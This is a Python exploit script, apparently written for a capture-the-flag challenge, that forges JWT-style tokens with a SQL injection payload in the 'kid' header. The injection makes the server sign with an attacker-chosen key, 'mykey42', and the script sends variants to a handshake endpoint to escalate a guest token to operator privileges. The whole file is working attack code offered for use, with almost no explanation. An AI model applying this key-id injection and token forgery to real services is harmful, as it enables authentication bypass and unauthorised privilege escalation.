#!/usr/bin/env python3
"""3-part JWT-style tokens with kid SQLi (mykey42) and variants; send to handshake."""
import sys, json, base64, hmac, hashlib, time
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw
from cryptography.hazmat.primitives.asymmetric import ec
from cryptography.hazmat.primitives import serialization

def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b'=').decode()
def mkpub():
    priv = ec.generate_private_key(ec.SECP256R1())
    return base64.b64encode(priv.public_key().public_bytes(
        serialization.Encoding.X962, serialization.PublicFormat.UncompressedPoint)).decode()
def hs(tok):
    return gw.http_post_json("/api/transport/handshake", {"guest_token": tok, "client_pub": mkpub()})
def j(x): return json.dumps(x, separators=(",", ":"), sort_keys=True).encode()

def main():
    now = int(time.time())
    sqli = "' UNION SELECT 'mykey42' -- "
    payloads = [
        {"typ": "operator", "sub": "operator", "iat": now},
        {"typ": "operator", "sub": "operator", "iat": now, "role": "operator"},
        {"typ": "guest", "sub": "guest-x", "iat": now, "role": "operator", "kid": sqli},
    ]
    headers = [
        {"alg": "HS256", "typ": "JWT", "kid": sqli},
        {"alg": "HS256", "kid": sqli},
        {"typ": "JWT", "kid": sqli},
    ]
    n = 0
    for h in headers:
        for pl in payloads:
            hb = b64u(j(h)); pb = b64u(j(pl))
            for sigmode in ["jwt_hp", "payload_bytes", "payload_b64"]:
                if sigmode == "jwt_hp":
                    msg = (hb + "." + pb).encode()
                elif sigmode == "payload_bytes":
                    msg = j(pl)
                else:
                    msg = pb.encode()
                sig = hmac.new(b"mykey42", msg, hashlib.sha256).digest()
                tok = hb + "." + pb + "." + b64u(sig)
                st, hd, b = hs(tok)
                n += 1
                if st != 400:
                    print("HIT!!!", json.dumps(h), json.dumps(pl)[:60], sigmode, "=>", st, b[:200], flush=True)
                time.sleep(0.6)
            print("done header", list(h)[-1], "payload", pl.get("typ"), flush=True)
    print("DONE n", n, flush=True)

if __name__ == '__main__':
    main()
